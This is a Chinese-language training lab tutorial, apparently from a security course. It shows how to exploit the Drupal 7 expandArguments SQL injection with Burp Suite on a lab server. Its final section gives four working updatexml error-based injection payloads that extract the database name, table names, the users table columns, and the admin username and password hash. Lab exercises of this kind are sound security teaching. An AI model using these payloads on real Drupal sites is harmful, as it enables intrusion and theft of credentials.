---
title: "对目标服务器的 Drupal CMS 漏洞进行利用"
date: 2026-10-18T09:00:00+08:00
categories: ["渗透测试"]
tags: ["渗透测试", "Drupal"]
description: "理解和掌握如何利用Burp Suite工具构造恶意请求数据包对目标网站进行SQL注入漏洞利用，获取目标网站相关数据库信息。"
---

## 【实验目的】

理解和掌握如何利用Burp Suite工具构造恶意请求数据包对目标网站进行SQL注入漏洞利用，获取目标网站相关数据库信息。

## 【知识点】

Drupal，Burp Suite

## 【实验原理】

Drupal core 7.x-7.32之前的数据库抽象API中的expandArguments函数没有正确构造prepared statement，这使得远程攻击者可以通过包含精心制作的key的数组进行SQL注入攻击。

## 【软件工具】

- 服务器：Windows Server 2008 1台；防火墙 1台；Windows 10 1台；
- 交换机/路由：交换机 2台；路由器 1台；
- 软件：火狐浏览器，BurpSuite

## 【实验拓扑】

![对目标服务器的 Drupal CMS 漏洞进行利用：【实验拓扑】 配图 1](/images/security/sec-9fca04f36963.webp)

> 注：为展现拓扑完整性，拓扑中为实验的拓扑启动的是子任务实验（中灰色部分表示为未启动状态，蓝色部分表示为启动状态）。

## 【实验思路】

1. 访问目标网站并配置代理服务；
2. 用户登录请求数据包抓取；
3. 构造恶意请求数据包，获取目标网站数据库相关信息。

## 【实验预期】

能够利用Burp Suite工具构造恶意请求数据包，对目标网站SQL注入漏洞进行利用，获取目标网站数据库名称、数据表名称、字段名称和详细数据等相关信息。

## 【实验步骤】

### 1.访问目标网站并配置代理服务

登录实验拓扑图左下角的【攻击机2-Windows】，选择并打开虚拟机桌面的火狐浏览器，在浏览器的地址栏中输入URL地址：`http://202.1.10.34:8080`并按回车键，页面显示网站的主页，如下图所示。

![对目标服务器的 Drupal CMS 漏洞进行利用：1.访问目标网站并配置代理服务 配图 2](/images/security/sec-ec231376a3cb.webp)

单击火狐浏览器右上角【三】图标，弹出菜单栏，单击选择【选项】，如下图所示。

![对目标服务器的 Drupal CMS 漏洞进行利用：1.访问目标网站并配置代理服务 配图 3](/images/security/sec-a48c18273a66.webp)

依次单击【常规】→网络设置的【设置】按钮，进入火狐浏览器代理窗口，如下图所示。

![对目标服务器的 Drupal CMS 漏洞进行利用：1.访问目标网站并配置代理服务 配图 4](/images/security/sec-214557d016d5.webp)

单击【手动配置代理】单选按钮，并单击【确定】按钮，完成浏览器代理服务配置，如下图所示。

![对目标服务器的 Drupal CMS 漏洞进行利用：1.访问目标网站并配置代理服务 配图 5](/images/security/sec-28c3c829dfe7.webp)

双击桌面上的【BurpSuiteCommunity.exe】图标，打开Burp Suite工具，弹出窗口依次单击【Delete】→【Next】→【Start Burp】，如下图所示。

![对目标服务器的 Drupal CMS 漏洞进行利用：1.访问目标网站并配置代理服务 配图 6](/images/security/sec-9c9377f06cb4.webp)
![对目标服务器的 Drupal CMS 漏洞进行利用：1.访问目标网站并配置代理服务 配图 7](/images/security/sec-f657edcef315.webp)
![对目标服务器的 Drupal CMS 漏洞进行利用：1.访问目标网站并配置代理服务 配图 8](/images/security/sec-0a66ebd8c387.webp)

弹出Burp Suite工具窗口后，单击【Proxy】选项卡，并单击【Options】选项卡，查看Burp Suite工具代理配置是否与火狐浏览器代理服务配置一致，如下图所示。

![对目标服务器的 Drupal CMS 漏洞进行利用：1.访问目标网站并配置代理服务 配图 9](/images/security/sec-3da6c0d36504.webp)

### 2.用户登录请求数据包抓取

单击【Intercept】选项卡，并单击【Intercept is off】按钮，将【Interccept is off】按钮状态修改为【Interccept is on】状态按钮，如下图所示。

![对目标服务器的 Drupal CMS 漏洞进行利用：2.用户登录请求数据包抓取 配图 10](/images/security/sec-6582fa5dd746.webp)

![对目标服务器的 Drupal CMS 漏洞进行利用：2.用户登录请求数据包抓取 配图 11](/images/security/sec-23e813144bcf.webp)

回到在浏览器页面在Username中填写用户名为“admin”，填写Password内容为“admin”，并按【Login】按钮，如下图所示。

![对目标服务器的 Drupal CMS 漏洞进行利用：2.用户登录请求数据包抓取 配图 12](/images/security/sec-54bc5940e32c.webp)

返回Burp Sutie工具，发现登录请求数据包已被成功抓取，如下图所示。

![对目标服务器的 Drupal CMS 漏洞进行利用：2.用户登录请求数据包抓取 配图 13](/images/security/sec-37627f7e9062.webp)

为了能够多次构造恶意请求数据包，可以将数据包发送至Repeater模块。在数据包内容窗口中，右键单击空白处，在所弹出的快捷菜单中选择【Send to Repeater】选项，如下图所示。

![对目标服务器的 Drupal CMS 漏洞进行利用：2.用户登录请求数据包抓取 配图 14](/images/security/sec-24ac20292f3f.webp)

### 3.构造恶意请求数据包，获取目标网站数据库相关信息

首先左侧的第15行代码的【Log+in】结尾处加POC以下语句,并单击【Send】按钮，如下图所示。

```
&name[0 or updatexml(0,concat(0xa,(database())),0)%23]=bob&name[0]=a
```

![对目标服务器的 Drupal CMS 漏洞进行利用：3.构造恶意请求数据包，获取目标网站数据库相关信息 配图 15](/images/security/sec-aab5ae3ae132.webp)

单击在右侧【Response】下方的【Raw】，找到第74行代码，其中database()函数会查询当前网站服务所使用的数据库名称。目标响应后，可发现右侧回显结果后半部分爆出数据库Drupal，如下图所示。

![对目标服务器的 Drupal CMS 漏洞进行利用：3.构造恶意请求数据包，获取目标网站数据库相关信息 配图 16](/images/security/sec-d49c1ed79f0d.webp)

在左侧的第15行代码的【Log+in】结尾处修改POC为以下语句,并单击【Send】按钮，如下图所示。

```
&name[0 or updatexml(0,concat(0xa,(SELECT table_name FROM information_schema.tables WHERE  table_schema like database()limit 70,1)),0)%23]=bob&name[0]=a
```

![对目标服务器的 Drupal CMS 漏洞进行利用：3.构造恶意请求数据包，获取目标网站数据库相关信息 配图 17](/images/security/sec-e4fa0deeeecd.webp)

在右侧【Response】找到第73行代码，构造POC后爆出drupal数据库中用于存储登录用户的数据表。修改数据包内容，将pass字段后面的内容替换为所构造的POC内容并重新发送请求。通过借助MySQL自带的information_schema数据库查询目标服务drupal数据库下的数据表信息。可以发现当前drupal数据库中存在一个用于登录用户的users数据表。如下图所示。

![对目标服务器的 Drupal CMS 漏洞进行利用：3.构造恶意请求数据包，获取目标网站数据库相关信息 配图 18](/images/security/sec-a37ec1db786b.webp)

在左侧的第15行代码的【Log+in】结尾处修改POC为以下语句,并单击【Send】按钮，如下图所示。

```
&name[0 or updatexml(0,concat(0xa,(SELECT group_concat(column_name) FROM information_schema.columns WHERE  table_schema like database()and table_name like'users')),0)%23]=bob&name[0]=a
```

![对目标服务器的 Drupal CMS 漏洞进行利用：3.构造恶意请求数据包，获取目标网站数据库相关信息 配图 19](/images/security/sec-e82a7d6d708a.webp)

在右侧【Response】找到第73行代码，构造POC后爆出users数据表中存在的字段名称。修改数据包内容，将pass字段后面的内容替换为所构造的POC内容并重新发送请求。如下图所示，可以发现当前users数据表中存在的字段名称分别为uid、name、pass、mail、theme、signat。

![对目标服务器的 Drupal CMS 漏洞进行利用：3.构造恶意请求数据包，获取目标网站数据库相关信息 配图 20](/images/security/sec-d18a65a73395.webp)

在左侧的第15行代码的【Log+in】结尾处修改POC为以下语句,并单击【Send】按钮，如下图所示。

```
&name[0 or updatexml(0,concat(0xa,substring((SELECT group_concat(name,' ',pass) FROM users),1,60)),0)%23]=bob&name[0]=a
```

![对目标服务器的 Drupal CMS 漏洞进行利用：3.构造恶意请求数据包，获取目标网站数据库相关信息 配图 21](/images/security/sec-7abe04d7c84d.webp)

在右侧【Response】找到第73行代码，构造POC后爆出users数据表中所有字段数据信息。根据上一步骤查询出的字段，选择用处比较大的字段（name、pass）进行查看，将pass字段后面的内容替换为POC内容，查询出usres表中相关字段的值。可以发现当前users数据表中存在一个名为admin的用户。如下图所示。

![对目标服务器的 Drupal CMS 漏洞进行利用：3.构造恶意请求数据包，获取目标网站数据库相关信息 配图 22](/images/security/sec-d073fd6ba8e2.webp)

## 【实验结论】

通过上述实验操作，能够利用Burp Suite工具抓取并构造恶意请求数据包对目标网站进行SQL注入漏洞利用，获取到目标网站管理员名称以及口令信息，满足实验预期要求。
